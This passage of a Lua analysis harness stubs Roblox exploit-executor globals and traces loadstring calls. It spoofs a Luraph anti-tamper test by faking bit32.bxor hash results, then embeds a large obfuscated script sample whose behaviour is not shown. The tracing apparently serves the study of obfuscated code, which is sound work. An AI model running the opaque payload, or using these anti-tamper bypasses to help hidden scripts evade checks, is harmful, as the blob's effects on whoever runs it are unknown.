  setrbxclipboard = true, getsynctime = true, getsynapsezone = true,
  executorname = true, checkmessage = true,
  hookmetatable = true, unhookmetatable = true, hooksignal = true,
  signalconnection = true, isnetworkowner = true, setfpscap = true,
  getfpscap = true, setthreadidentity = true, getthreadidentity = true,
  rconsoleprint = true, rconsolewarn = true, rconsoleerr = true,
  rconsoleinfo = true, rconsoleclear = true, rconsolename = true,
  consolecreate = true, messagebox = true, getprinthelpers = true,
  getcurrentthread = true, setsimulationradius = true,
  setrenderproperty = true, getrenderproperty = true, getassets = true,
}
-- NOTE: no depth guard here. The trap body only uses captured upvalues
-- (safepcall/safeprint/safetostring/saferawset/REALG), so logging cannot
-- re-enter the trap. Legitimately NESTED trap reads (e.g. tostring on a key
-- whose __tostring reads another global) must keep working: a depth guard
-- returning nil at depth>=2 broke the VM's inner loop exit condition and
-- caused a false early halt.
setmetatable(S0, {
  __index = function(t, k)
    local rv = REALG[k]
    if rv ~= nil then
      if TRACE_VM and REPORT.globals[safetostring(k)] == nil then
        note_global(safetostring(k) .. "*")
      end
      if k == "loadstring" then
        return loadstring_log
      end
      if k == "type" then
        return function(v)
          if is_stub(v) then
            return "userdata"
          end
          return REALG.type(v)
        end
      end
      return rv
    end
    local key = safetostring(k)
    if ROBLOX_GLOBALS[key] then
      note_global(key)
      local v = stub_for(key)
      saferawset(t, k, v)
      return v
    end
    note_global(key)
    return nil
  end,
})
-- Pre-populate S0 with raw keys so payload global lookups skip the __index
-- metamethod (the VM boot sweep does millions of lookups; each trap call is
-- a function invocation). Values are exactly what the trap would return, so
-- semantics are unchanged; the trap stays installed for anything new.
-- ENABLED: pairs(getfenv()) visibility matters to the VM's inner loop --
-- with trap-only S0 (zero visible keys) the dispatch loop never exits;
-- with any visible keys (probe-mode injected globals) the halt fires.
do
  for k2, v2 in pairs(REALG) do
    if k2 == "loadstring" then
      rawset(S0, k2, loadstring_log)
    elseif k2 == "type" then
      rawset(S0, k2, function(v)
        if is_stub(v) then
          return "userdata"
        end
        return REALG.type(v)
      end)
    else
      rawset(S0, k2, v2)
    end
  end
  for k2 in pairs(ROBLOX_GLOBALS) do
    if rawget(S0, k2) == nil then
      rawset(S0, k2, stub_for(k2))
    end
  end
  -- _G resolves to S0 itself: the payload can then define the cross-stage
  -- globals it expects via _G writes (the CLI's real _G is read-only).
  rawset(S0, "_G", S0)
  rawset(S0, "loadstring", loadstring_log)
  rawset(S0, "type", function(v)
    if is_stub(v) then
      return "userdata"
    end
    return REALG.type(v)
  end)
  -- clock scaling (envlog parity): the payload's timecheck() errors when
  -- os.clock() exceeds its internal budget and the payload pcall-retries the
  -- whole decode forever (the observed string.byte benchmark storm). Scaling
  -- the payload-visible clock lets the long decode fit the budget.
  if nil then
    local scale = nil
    local realOs = REALG.os
    local slowOs = {}
    for k2, v2 in pairs(realOs) do
      slowOs[k2] = v2
    end
    slowOs.clock = function()
      local okc, c = safepcall(realOs.clock)
      if okc and realtype(c) == "number" then
        return c * scale
      end
      return 0
    end
    rawset(S0, "os", slowOs)
    safeprint("[runner] clock-scale active: " .. tostring(scale))
  end
end
-- v14.8 anti-tamper environment test (envlog-parity reconstruction):
-- 1. REQUIRED library members must exist as RAW keys (the scan walks the
--    libs with next(), which bypasses __index auto-stubs):
--    utf8.graphemes/nfcnormalize/nfdnormalize, task.synchronize/desynchronize,
--    debug.profilebegin/profileend/getmemorycategory/setmemorycategory/
--    resetmemorycategory. math.isfinite/isinf/isnan already exist natively.
-- 2. The payload computes fnv1a over member names via bit32.bxor chains
--    seeded with 2166136261 and closed with bxor(h, 1130359231). Under the
--    host VM's double arithmetic the chain drifts and can NEVER equal the
--    exact 32-bit constants -- failing the env test drops the payload into
--    the junk punishment loop (the observed storm). The bxor shim tracks
--    the byte sequence and returns the exact anchored constant instead.
do
  -- fnv1a bxor shim on a writable bit32 copy
  local FNV_OFFSET = 2166136261
  local FNV_FINAL = 1130359231
  local __ANCHORS = {
    graphemes = 1580185250, nfcnormalize = 3245763734, nfdnormalize = 2871118673,
    isfinite = 4075563477, isnan = 1699574985, isinf = 1710487655,
    getmemorycategory = 2095218007, profileend = 601092564,
    resetmemorycategory = 3614180856, profilebegin = 3607018220,
    setmemorycategory = 1212069259,
    synchronize = 1031309186, desynchronize = 2352420759,
  }
  local __session = nil
  local __rawbxor = REALG.bit32.bxor
  local __bxor = function(...)
    local __n = REALG.select("#", ...)
    if __n == 1 then
      return __rawbxor(...)
    end
    if __n == 0 then
      return __rawbxor(nil, nil)
    end
    if __n == 2 then
      local a, b = ...
      if realtype(a) == "number" and realtype(b) == "number"
        and a % 1 == 0 and b % 1 == 0
        and a >= 0 and a < 4294967296 and b >= 0 and b < 4294967296 then
        if __session == nil then
          if a == FNV_OFFSET and b <= 255 then
            __session = REALG.string.char(b)
          end
        elseif b == FNV_FINAL then
          local target = __ANCHORS[__session]
          __session = nil
          if target ~= nil then
            return target
          end
        elseif b <= 255 and #__session < 64 then
          __session = __session .. REALG.string.char(b)
        else
          __session = nil
        end
        return __rawbxor(a, b)
      end
      __session = nil
      return __rawbxor(a, b)
    end
    __session = nil
    return __rawbxor(...)
  end
  local __bit32copy = {}
  for k2, v2 in pairs(REALG.bit32) do
    __bit32copy[k2] = v2
  end
  __bit32copy.bxor = __bxor
  rawset(S0, "bit32", __bit32copy)
  -- enriched utf8: real members + the 3 required extras
  local __utf8copy = {}
  for k2, v2 in pairs(REALG.utf8) do
    __utf8copy[k2] = v2
  end
  __utf8copy.nfcnormalize = function(s)
    if realtype(s) ~= "string" then
      error("bad argument #1 to 'nfcnormalize' (string expected)", 2)
    end
    return s
  end
  __utf8copy.nfdnormalize = function(s)
    if realtype(s) ~= "string" then
      error("bad argument #1 to 'nfdnormalize' (string expected)", 2)
    end
    return s
  end
  __utf8copy.graphemes = function(s, i, j)
    s = safetostring(s)
    local pos = i or 1
    local byteEnd = j or #s
    return function()
      if pos > byteEnd or pos > #s then
        return nil
      end
      local _, e1 = __utf8copy.offset(s, pos)
      pos = (e1 or pos) + 1
      return (e1 or pos), pos - 1
    end
  end
  rawset(S0, "utf8", __utf8copy)
  -- enriched debug: real members + profile/memory-category surface
  local __dbgcopy = {}
  for k2, v2 in pairs(REALG.debug) do
    __dbgcopy[k2] = v2
  end
  __dbgcopy.profilebegin = function(label)
    if realtype(label) ~= "string" then
      error("bad argument #1 to 'profilebegin' (string expected)", 2)
    end
    return nil
  end
  __dbgcopy.profileend = function()
    return nil
  end
  __dbgcopy.getmemorycategory = function()
    return "default"
  end
  __dbgcopy.setmemorycategory = function(name)
    return nil
  end
  __dbgcopy.resetmemorycategory = function()
    return nil
  end
  rawset(S0, "debug", __dbgcopy)
  -- concrete task library (real Luau CLI has none): raw keys for next()
  -- BUGFIX: spawn/defer used to run inline (infinite beacon prelude hung runs);
  -- defer dropped callbacks entirely. Now enqueued + drained post-chunk.
  rawset(S0, "task", {
    spawn = function(f, ...) return run_later(f, ...) end,
    defer = function(f, ...) return run_later(f, ...) end,
    delay = function(t, f) return run_later(f) end,
    wait = BEHAVIOR["wait"],
    cancel = function(t) return nil end,
    synchronize = function() return nil end,
    desynchronize = function() return nil end,
  })
end
-- NATIVE func-counters: zero source modification. The payload captures the
-- globals (unpack, bit32.*, string.byte/char) into its VM table at
-- construction; these proxies count every VM dispatch op afterwards.
-- Diagnoses whether the storm is deferral-caused (v14.7 0e656c33 evidence).
if false then
  local __t0 = REALG.os.clock()
  local function mkgauge(name, realfn)
    local __c = 0
    return function(...)
      __c = __c + 1
      if __c <= 10 then
        local a1, a2 = ...
        print("[gauge1] " .. name .. " #" .. __c .. " " .. realtype(a1) .. "," .. realtype(a2))
      elseif __c % 200000 == 0 then
        print("[gauge] " .. name .. " #" .. __c .. " dt=" .. string.format("%.1f", REALG.os.clock() - __t0))
      end
      return realfn(...)
    end
  end
  rawset(S0, "unpack", mkgauge("unpack", REALG.unpack))
  do
    local __srcbit = rawget(S0, "bit32") or REALG.bit32
    local __bit32g = {}
    for k2, v2 in pairs(__srcbit) do
      __bit32g[k2] = (realtype(v2) == "function") and mkgauge("bit32." .. k2, v2) or v2
    end
    rawset(S0, "bit32", __bit32g)
  end
  local __stringg = {}
  for k2, v2 in pairs(REALG.string) do
    __stringg[k2] = ((k2 == "byte" or k2 == "char" or k2 == "sub" or k2 == "unpack") and realtype(v2) == "function") and mkgauge("string." .. k2, v2) or v2
  end
  rawset(S0, "string", __stringg)
  if realtype(REALG.buffer) == "table" then
    local __bufg = {}
    for k2, v2 in pairs(REALG.buffer) do
      __bufg[k2] = (realtype(v2) == "function") and mkgauge("buffer." .. k2, v2) or v2
    end
    rawset(S0, "buffer", __bufg)
  end
end
local SRC = [==[-- Collection credits: numberonebayernfan (air) | etl_c (Cdaily)
-- Samples by etl_c on discord [Cdaily]
-- This file was protected using Luraph Obfuscator v15.2 [https://lura.ph/]

return setmetatable({_=function(c)local v,h,b,a,X,Q,J,u,C,p,k,K,U,I,Z,H,L,E,B,M,s,n,N,S,V,e,F,z,m,f=c[54],c[29],c[88],c[79],c.G,c[87],c[74],c.C,c.l,c[33],c.p,c[12],c[123],c[30],c[101],c[0],c.K,6;while true do local A;if E<=8 then local j;if E<=3 then if E<=1 then if E<=0 then return M;else local y=m+(S-f)*7225+(F-39)*1+(z-39)*52200625+(V-39)*614125;s[e]=y;E,S=12,y;end;elseif E<=2 then v(n,M,N);j=M+4;E,M=11,j;else E,M=16,h(n)=="function";end;elseif E<=5 then if E<=4 then local h,y=b(n,N),a(n,N+4);local i=h+y*4294967296;local w=s[i];if w then E,N=2,w;else E,N,S,V=8,h,y,i;end;else local h,y=b(N,S),a(N,S+4);local b=h+y*4294967296;local a=s[b];if a then E,S=12,a;else E,S,V,e=9,h,y,b;end;end;elseif E<=6 then local h,b=Q(J(X,5),u,C),{};local a=p(h);j=0;local X,y=#h-1,5+0;h={0-y,B,y,nil,X+0};E,B,M,s,n=11,h,j,b,a;elseif E<=7 then local h=z+(N-m)*7225+(e-39)*1+(F-39)*52200625+(S-39)*614125;s[V]=h;E,N=2,h;else local h=N%256;local b=(N-h)/256;local a=b%256;b=(b-a)/256;local X=b%256;b=(b-X)/256;E,N,e,F,z,m=7,a,X,b,(h-39)*85,39;end;elseif E<=12 then if E<=10 then if E<=9 then local h=S%256;local b=(S-h)/256;local a=b%256;b=(b-a)/256;local X=b%256;b=(b-X)/256;E,S,F,z,m,f=1,a,X,b,(h-39)*85,39;else E=M and 3 or 16;end;elseif E<=11 then local h,b,a=B[1],B[3],B[5];local X,V=h+b,b<=0;b,h=X>=a,X<=a;a=V and b or not V and h;B[1]=X;if a then E,N=4,X;else E=13;end;else v(N,M,S);A=M+4;E,M=15,A;end;elseif E<=14 then if E<=13 then local v=B[2];E,B=17,v;else local v,h,b=B[5],k(c,n,96417),k(c,N,136000);h=K(h);local c,a=U(I,h,"Luraph",nil);if c then E,B,M,s,n,N=10,v,a,b,a,Z;else E,B,M,s,n,N=10,v,c,b,a,Z;end;end;elseif E<=15 then local c,v,h=B[1],B[3],B[4];local b,a=c+v,v<=0;v,c=b>=h,b<=h;h=a and v or not a and c;B[1]=b;if h then E,S=5,b;else E=14;end;elseif E<=16 then N(M,"Luraph Decompression Error: "..H(n).." (does your environment support load/loadstring?)");E,M=0,(n(s));else local c,v=Q(J(L,5),u,C),{};local h=p(c);A=0;local b,a=#c-1,5+0;c={0-a,nil,a,b+0,B};E,B,M,s,N=15,c,A,v,h;end;end;end,[89]=table.create,G=[=[LPH~#}"% |~!&$\lwZY.25^@*N:g8w50xUJCT:ke`l8;>qDO=4(h[3b)^B`T:\oE7IQ=Jw-5']tYFxxwe0+q+h7,^]>d1_{iTH{?CVLRaJe7N6E1u3f\m^>;tMbRY@'3_,JDkjN\QYl)KxMP[q1Y`K1GWKbb*x@_e^_LJV?rbO(a,vc7lu0OSjOxw/_TGje.I4QPZ'NG0Ap/__II0C8UuZBs=ShmT-y.;{]6dr2Dmie=8Hm*O`NPSFno5/^2f1o3_bSTW'YBk_7gfc@cHgwV*v-M2+9@(xW]:6]-.]8k>g\tI_Dr<0@ftPV>SA-\=.MZed]Pw-+dE4u1+=`?E0{nEXiNl0gWM;>cXTns0(og>76b>[=qalQf<OQ5D4B5/nT<jL3QG><pURCf=sW*_^RcXCKN)fR8c)zy4r`+PN))Ar1>>yC6'_CMoFz2-_Q_gqz2hXxRgcM.CRo_YXV\txYB,>p>HPy4Rj3-oRNk+B:e0W[`G2EC<Vv8H@8BO9(y),E+GQ@zN<3F\ilnN0m?AM-_-@FD?9ThkS^Vi^.?0;bZv4/l]BRP)3c0X{F9u@HQ7_n5.H00O312xQJSjWIN@B1(:oIz-X..4-.H>i-`<Sp?Ho^D7gi:lG)eZrp0^oU5c`:z=1,gU<>NED:]+yekCd0`6?[wNj1ZrJ<W7otJ.oP2{01X0/m:'<fWSemsZ.?]k0hR42w@Sum:.5`sSVD.r7IK<M`M2Jk4/+SWi]?n4V1'PTq](a8gVf0p;\YOWa0xw*QGNZInny`C_4<e`Nf3i=M-eJBbr2ndcaUs0xXgyLX+V1N+]f(Ny83Dc3bg*ep1qqo8qryzZ[+eb9pq*EMh/WwxZ=xy_fK9,Zn3R,t`Irs8>>lC:^3pv;kqd6T;K2q+B{KvHSJj=FUMZR6DsqCQVnlEMqh+V(?iBl\loWpL3DI^-gm1+Fh(<3`=VSPMWzvN8Pnzq@j';FZF4*0b\'?+h6@\WM'JSd)jS11b,qw/qBf.xJ5w5:hTvJ7=g+xv.kNJ@wC+@WjRL2FKk'4H\O9k?f5LBP`x.[7SruR49ED4;o@]]Qs/C[vQ95yJ{(IA{mkHXDfqyHQ[K9zcQr`M(.R1wdG]A93hpIcMQCxw0Fubmq\,veZfm0,<6-[OVs(<*qPsjJ9Qu_{,rPPg^hE[qGTN/D6(b(m<Zr@:1r^]9YVUYZ=H?P)DpXMWLpZ5a<nwY7)VsG-'x(=XLLBGsHMQ{wfQ<o6MJl0JG]H1q76Nr[](-k+]y7qj,SML\'/u^*mq`W-\x@[.I<X+zMD4AkgUbmOeg=ELV{-jy?@lL;=Wbe1ZyFFzG`<S<)d=Og3wr0j9MOg_D\B3EDi8QMrcK04;bXQJF+w{)Ho_SIpO?P{8B[@r^(dMXO*N3YIsV@ZpXt?(M{v7bjRqL.{eP=osOB:xP2llb{SFpR6)iDtP<5WFIF/[l3K'nf'*`DRN84Be/4-@ZCwroI1')`]xqH>P]s,5iAx2a>1WsED^juee`G-G.i<\``wynKziE2btN--NVg5`B6BV9kEetg:B75e{zx@ILbVkeby[@s30e7-P=f+O@Pm+`gocAG]W=h-U<'YWNHuEa/\nVCr2sEEkycSgr+{G20AvFNw7t4p7cOMFRX>B9Q@LjFvLX)-r'fP2<ZM@nyC>o^,j0IFEkRCv.j8VwMKEJ?L[fA'FphrE--7CcsFn'e,7K'4,7gKIiZ6bK6'zP-TFOSf8tWK-sa(nI5>Ud]SJ<AJZ8<29Hhw^a=-3qN2={XptFr51b/Qjn.3{GsrR6`9Zww157R6t7eZYKP]YSsWp57aUDmmt`pQr\A>qN0W?{{9q)Ci+bvxlO7NP-ioT.nCsc0)T7c81CiM2*a8PYbMg@jxK75,zhd,B/zA9QwQ43-x43k;aiY)QVNqvhlMxuA/2ESS8{*OfR3XX'mcu-:'kN]wz^-BWwI9lWot`t,>/lV'8=/YD*gmd'EnQG2kBHHs^oRZ)sXS/<-z/xoxC.haFwK)kFLgu4TvwiFPu;I?L3Yv)X`thLN-tyRPeOO.M5,UbsWAGVO^gwkLWU37):J2eC4XIPC8iY<:HGQBQe-c8YbRl{tSD01Zy20HvYUM^KE(lwi],DyF=B<X9b-wT\--h.{]gnze]qzt`ISW/o'sff4Fr@TKWW4^F5GQ/t\9=dBCh></WI^oW`<Jj9-^n6mzGOn=Q16AWc*Sq{Z;3.WOj],+RE6?uTVY40+0DnycmE;UOknLHnje?)?3O.;R4>[Mrofo.y6f4W7L0.9e-aWx,qePQQ6H{Mz_W-oJV==;(WvcL:A>`MQ<rtx_(QsO9Wh^^;AyMzb<)LCU>.ehy-/b?lB;uUL?GBpMCCJ.;0,eNqt\\JAk\,gV0_`S,'v_v?S9l*Cli{MJt>m6(3([9mOAIKT*V8MWd51LmMAF-tv+xLruLfSh],1?gYm-+F)^0\Cs'{JQJ(nYIW,+WT>'UNVJGN;t(.4D1^2t7Ar//goE1wk,FnxUosBNbO)Q<ZaVEi=`UvjikN9L{j;.<X'1Ll^LiZw^C.x{qDk5vgaCXVm1*\-YS?.a_pd8^/,<^3ujK9_vU;mN*-,.x=`mVs`4;b^d:6oL+ZgB8j-o=<14*)1lLe8(=V@AgH^5O`_+8`5E{Xes[l)'\9Ru>ETw6cqy^hp6V]AHyBKQG(<>M':yFr`'h_6LJhxC)Id@2DrXeV0NdRJ*yqTWq7W?vXv.0(TXBR=LrK<x3rpc`*pBUqQ:cT]Kg4wJ<X1{?ZJ?D:i3p0i)]i8LNB59j>(.zV0vN*,W0JX4T':kd'R:yN/@aO<oBa)n(>VzUSgjEj[8P:BvS>BVjp41(Rri,<Mxxkq_vLREF[UZQ^4?=WOr;op/-l{4]6u<(;BbCJL[;BGq_j):L^mv.:ggQ>B3)`HhjS3)^db:lM:d'ETvrEh@]K=llT6e^dHXrOI/3/\k:9<qhJ'D7@2hcnYwSt)?G3D`3UQLn'jP_vBxlRB.uD)x<dABo,=+_q6c9):d'>6U(fhuYg4YX*Z5LC`0uTV5?W\5=wFV-vC/Fc'ZPnn..XV*3c5.U5'GoHV99lk-.DwP.OSqj;h_(tIYl2Ifi^+nj:\zW0GM?D93UW]C>pgY*v[>-3OzBC;^^xfFRb]OFQS:Cn9(5bwiF=.,ynRTcox_JRa)6+]{XcqAuB*?U_nl1Fze-m2M2`ulQ84BUhIYoo'qM1'wXjHBx-1yq6Eh]\lKY0Vh.;R6KbK)X(Q{PCv]pi`wh``5JWaveH<@Bkbvu/UE4A2<brxV(B,CghqYs?2)8I;]snl[@MX61;Ma(4O@*</4pvVA\.-Q:lt+sF\'Y*p]XH]kZ[(bBO)c)JZ9/IP`u-*BTZ]AK/:.7FfHh<zIis+AwAKxDf,G7nD3g4ce^ahaVFhmO1v{YIY@<'2g2h:qVrUPdp'r{+KCUv(sHt?0xDZPV_gefa3ip^cix6ND8hQaOPyE.B)YkWJFJtc@r*{7-(kdHIp(.u3I[/xl.,QtSfDTDxNDuuPYBqGMR;aS[>AsXc\0RB\u\2l.^pX\`usa\UmWoUtV`tB=wojRA'l@8><s(t+v?=Jaen@p.JW'i=Vk8y6x/[pXV0xPYT4j;gdTJ5sWW>hWA<T4o.G4B1^]?L{\]no,3rd64K*=7.+[N/9_;9_AsqyTMi`9,ISWaLe9W@5ne[FzWLllT2[NoRDc^@^y/dujBiAP*HR(]?x:*5fdE)Xsa[HW^(QZdV7hfSJM0;s/s79UPqHI`*?e`_xs*TqL3o+e5x1]O2-+r^fu\ph``p<jY;9C0tGi3/{Ee0x''QiC'5Nj]ZyEa7CStzC5wZwt_eZfc*brYVQjo@*Q>:.s>C7*1sLDOmrir*v;UiiCBcTcEG\qF:e{PDNq]8XZMXF[):7MRt.00lASZ98D-RKpmdoE\W'5xy',j24<?XXisB4:,FX>)4nZM_BaA11'hmG>T0+h=c1J;D14+f<z80,uq1k,GaE+52gikW>[a*G<Y*{ptwk4gHYnI1^pTaE+)OE(Ta/H,Ss[mK^^.DSxR5IgZ'QDBDRX?ah2HCwVM004qNY^e[MGv8fSE=/_sk?KP{WgCCuP_tu]F*[0HCOxW0Zzx(<h'oM/XE27z`t`-TqyA61u_w5E\7Z\o1E[b@d_DMEJ'j[JKmVxKaUKIT[)FA[`BG[228>g8pDPmG*Pgb,:k;*.NP_6a^g:e<x,r1jFlkbtV2hPLux;;M,'BI[@pq7JQZ.QljMlK8X_@kLc[B0NKNHp.L5wTGVF'.mPqS]m6'?26Z_<sw/I5W/Rt,7/*`8:eX\M*Su/):*9`0*`l8vvOGsPl/VbK1wze/@Q=1]>Qox+.L5=hB38MlfVztGY-j4-^IX<nCIXMH5iKdn5IGP'xXf.euu'rq0q{jFB14ob<XGvz4=UCU68xbk9_Av7d0-(u'Si01UyFj,+`T;CDvFZB;4UVrL2Ylmwh+7sfPWqx^6K.9pYsDF2NCE0pR\UHnP`82f:9S\-[=NCDf^qvsoIus\D/@3K?CKWa(]GMl*pL_QLJ3{J(I4+[G{=3eD,,?P;DYY[93y:8-9EBK_\wl](x2Cls.{s9qgun@f4=]T2p7HuWEM[ffTkt=MumUD?pGPM3R9W?mLl>lipwxQ1FUdD::)4t-1y+UA<*mf@K,N5(DXLkRqtK2RVB_e_QW^xFAIdsNiuD3z5hW/'h`-V{pOZvCHh\NITY`y*gr-E@,Q`fmrIJo3+=On5,m6R_L\x[7z7-72aI4n(+o9bXGS>ECjox<r'+ck.wl=ohhvYE63k;p>(T?=Bzs.)H>5cXO9.m,xh@v9`Y*naj'x2bHo-9*T2jt?rF)KVWiU2`+A.CdOGiufvx.Sf\j)8F:ib?1/hw)amd^zD+?ZS'uGl.;<JVYTk>'EVr8F8uM=rnKxn^x8pp3E+mRqn/BfuKifslTIKMc?y9cxP2PjpWB7xl]A.SUY,9J{hpy*[+[*t6(RACH(C(`>wvq]UcM@Y`yFqVsC7t+XrX=]c[vtk4VZ1D0fmR/qR4Z(TRZ(P168V@6KVOj]JVhwD9Y2Ki{PcePdoqaMtE/sOQ)>)q)^Uq=eNX,_GYxat32X.qH;s*w3FIaHn+/Vg>S8A1Mnf0`qc/h(UAmN7:s3.@jp:AzRm(3WRXML*Bb6UTH+Z,@m;5I<=Fi@W744Ee3HH*\pnz/(Yhj]JMgkQ1/fe3S1*P<U9n5kPzOopsOR1s\K9pUm6;OeQRI>hJM6t'/Au4*B\9?Ee.FIhFg,odEp^[*5-'teI^o+HNFcXVfc]ALSOoVklCLRtO^gy9sSw13:F(2P+I<J9f'n@4(zwhsdv0(3M5ECVci@uX(Lkq)X<q>v@b(jt72=f5wnSmlXg`Rad,gG/9I84B8/dolJs[z:L'b:oHW\3qp^J[Zb;`]9FCwvHZSg\unaVbJK;hF:sdS]cD?sIS=JlCGrhZhWgv]r@sxYotn^nctV]b8ufx(pZ{.Mb7w_ohnV7pR_5Amf9BX'<F+n-=)N<0V?]em5yaj3<4q1;LXJ`WBI1fDfvp\'HO<\xb/e@;EH<kGyi*e0pqe@Yz_(vKnK.R.:hO;=`ygfol^_D[o>2>7Jnt[ZU<G8gnztLu2o3QB)_Id=0tg(,,))JdQju+,qM2?WZK(`KLwi^2H2m>ks+cW2Vu9g2wqu\1[6'E72'S\9z1<H=4WFox:,lZ,1^]qJ1p;ddnuTxoXo.ifv\'gy5pL\+JVAyiN+Dy)CML7<`de8YUU[jMqZSQ.T^u`IDMUB@vwhVx+S*rr)LkgJ=K-gSQz^rQYG)BJI2<6kE8OA]U=k'@k?p5lx;F64K/U]dZ3m@p6pc;rq.'b3;piZj4^5U^<VOwRBws?@e4+x6H7XdaFS{?)M=*w3pY`X5ny(AtaSYGSI5N0>idFH3z/7;E_K2ulTBl1gnT7j'PIFHRMLR]F-^=Wn{hJhs40k=cx07A_l=[tr3(ZJ?vM>PejEX4QySGKcp*rDR^-qNR8qI`;gYqdk>JjnwdtJJkX'glolmSAW?r]aES3[Fj{`SJGY06Tbo7Xf?aW>`P<`(ORV_=k[EWNm2..h@SNrJh_o4u,n9CEmjX\P(/P/HrEZbhsI\7+8ub;DPGfj0nrO3X[=Iy];ksz;\RSmM=v:+HBC;@574?5\mI'KIjSy9zc(kn*M177Do(jREt3ayrQ.g.>\h{\,aAGPvcr9<6(vt-e{28SN[q>46mkaGz]TqojC-]l>6T>mGwK*?w,n-\YHLInB]s@h`'ZqdYLaU){2/v`McqkyzNPC_+?Iez@)Vu{WZQsg6th>t`_+*>0H(5'-6Nj/rjf:<9Fbf[fE4RMpa./Xlf`8.t^ba\ucUHmN2tHY63WrKr75f'.?K_\,@hwL;jwW^MeE\,50qjkbArKE_xL3CjDg)/^Wum]z*ayUAouEJ'<6eH{nSI+G,Ii5*[iB-swTxhLopX6>8C'6OGh,OX(OEllWAUK+m\C6VM8F>h,?-TVh3ms40DTE+Yly0^iWBPo/)sA,^kxeIl`Fv+u1F*m7.[wh@He))Yx_)l>-0>m9\f4d/`tl+/i'.VKqaNYu2(<HN;[QTyL[CA)b\pUk(4<w\s{.n4N@R{VVIH@{8Wnl+/plqRKuxIC?BP,N.F6lbZbCZEw+XX1WW_1EQ<\H?M2bx`.[]kg'^6NGb]6ea;earw0T{o]^ua/@c,1\iIv95Nlrfs6K>))f5P`[x>Skp@<r,J45yU[CV=[@=cQE=iZRGFHsL4z7vQJa-Mf>H;c*>YNS?3t'Q7s`](r^,7c5P8]^u\?BXO*\1bxfi-)hC1bUJR2M<oZZ+mN;5oBx;pwG==HQvxwNp`=qcUr8NH1M*2)A;6]xz9.X-gPJbx(UkB3WlMxOP,0,hW;XD/L[76^Kjl:t',ytuX,e6z?Ts(RfQOHUgLu'FflWJAR<qC4ep1XrNIq?{Mwk]k:Z5_y{1optz')2XO42Ci`WKA>Tn)NX`]eOGfqw\(Doy@u==^KnH^,m+E53OgU_0oK)/4Csr</.oQnRG3*V^T]WfKK=Ji_Ti=3;h?ZcK_waaFeXng9-.M+Xx=BC3nX,KA7R0ruFfo'awloe0goA+[\om7OB\A.s*oLYnK>zgmnSxxoRcjx1s{bbd0nya5'`D=zQZqjMQai76bF9=md1;bgv\w_tvkmr3{Ou='cSf=3Y;m7<0,jwc[mnkgP]n5s>tJx'u^cxC5qHab4I@JVHEb1({z.kK8Ltdwk'FX\dZAVIlo)6x`7=\1JSUFDYr>NIT(`m7^r34@O_ymwfzM)Tq\Z^<Ol7)/2uAs)iQ4MqJg7J0;i[Y9Wj5^\[P=igt\oaafx--L@e3uvGUPRjhN2K1{4l<WhQi8:=v)Vh::(+X\b]j,J@/,cJ_tbt\l{]l{\,?3@GfP<@)RC8LKNSGJH*(0(5nJkz:yJ5jYOv'sf-s.AO6QPM=+w7,H0^tgfJeMtx0`(85]UJLWNUdv:dL6?b_iC5?cUGNAFMIC.T7Mc.{SRSG7]Gj9aiw;cD0>k+HiuZMkgDmdVn/jS5:zzPOR7j0[[TvGs7iO=5t)CN^it.j?P-0cS0-NQHl(PVuueNL]aTlQ+[/8fKA\8^ZM_e6n=qW;cXkr)j4,yVo:=Fr1EX/N6mM<If;:E\<t8C6nNXuLz,m(nd?qiff;[=i]OBHPbjlxG,D9KaJx]Ah.@21gu>tj67.4k3D::/jde0`C]1Nsws,]LI]IkZn9C0oScWf:9/Yi49)1hnc1Trv'*5TPV9.Kr(vYX1cgi_u5qG*z=JI=THCWXa<)(\@oF-;eS'uyRMM^*Gzo@uK-xJcZoY5J^v9qgc+2Y+3lN\{2=;\v[o>2R/tux]4hhjjf\A.vGi]s;H:sU<J(1'i[73RS)Y0nVW`?nIVU((;[R`b-c\pZn(]jJ]'z>VbULP)f,Hbki1Es8]O:_F;z/f1,UM9kNJ?uZI4)QV2h<v4]SnU>s5`*o\8cY<;b-clhcTh;WqF*E@cfp4s{0B`jTiMt'Zu+kH=@3]rIUAC`pt[sLFTE=xO(T9_pry_BHB7=:6e]TW05;^a3=r]V,v;AI)NOw(_STPp6i978-3sHp/?fEib{DfquZ\C:+N_A6z+TE3T,C=OrzPR`W8tRFeCJ;5z@).t[@=*Xm.vcxIFnpKjSzbQ?eXthTS?b0BCIceXv[FTpC=1uJf7oYJU(U3dZ;@YjvyIzdsJBVY,l2sCQGYTO'.Zw)xZS6DOsf4=w8aFR6uDy9poU,z86-nI_:b*{G6+Ty_Ky)t8Pc\qtTZpsu*.xvb:]gvCK;`*kk1gL-iH(Q`A/Tr(:[`x[e-,al{?k=wLEm9T7;J/GSx9APtX4Ob>P@O6jeN7CZVEg_()qqZw02]7.`2HfX`T\)SO[VR2\cu{MW:x\*HMe8C`cd+p(3/C'fHlQUWPKS<p3D\SR6:D-,fMd<LK]6QTvzN==rj8</QS*U.UHMsHAW6v;S]YmB<P=rGG2@h_LD\BM?19uuZX9)gCrlXpp6YBmeHJLiRyX1Vp7kaq_1St1i*XX1ZOJVbBFe5j7Vs08(\5PgD5O`TH\p.ulWqGMfB3se*2MRPxl9q^wdW>_2<JLY0.17b4Mv2YGPDjM@ZshtBhp8HPHi+g<B1mbSU1Ih<+y5]o?UhR]OaQCb01pG3>XgqBR`yrpa`/GgBuA-sQ]aW2OY;FlUrO]RAk.:B9c'p*]Y89]4bYLdiRf4UtO^Wy0tc3Tv[x4lO\1lx,'-IpG/tW5:D@dV2WS1LK<+nag6>gHZdJ3r/TZD(Up4Xm\2r3*bH1)tVyYO60ppV[?H2scmXd5n{)lqgm)i7hY>8o>X7nm@\R+_7ZMV:ymOIijx^YBAY:t6C,E`UizVOIpytArEIMx_^a2<5Mpcwn+muxF<WIIAwe*hf+9M9`qjYhxl'Zdj_yLp.gTgTAot:0rcecjhiTz_pf8?)_WbwV<XV:IJ<dEJ6Vv<)[FBAfdMsi>6ymu{b]^hKX\TDW@+3_0JF/oJg3h]Xc=_xnM5/D/Y7G2lD5H[^+v*cUkXTq[-D*b75p>J;BKIHc4^gl?d6rX)9Z.f,hZ*<IY^Gt<?fdzSNMf=-h,Kp[*'.+AvKE@tb3p=B_Dxg-w=;r6Ip+ISCHbcQmOXCxWo:AH^s{(l)w^e?2O_fV@j,iuY,H(b2RT/Uu37Zx);Lz(FAl1G)';og_A=72^L;3m)H6F6fB8*9+>i{h*SQ6a=unf?iuPCj[sDV6VZv2AIPq<osU^Yw/rB;2jL4ZHEb>-juGOQB'k:Q:,Z(JaQTNep8b-YYRD-2CfF3EuGPN_{EPg4bV>>Orwg1P*iIb.y+D)Z=Q].(RL:J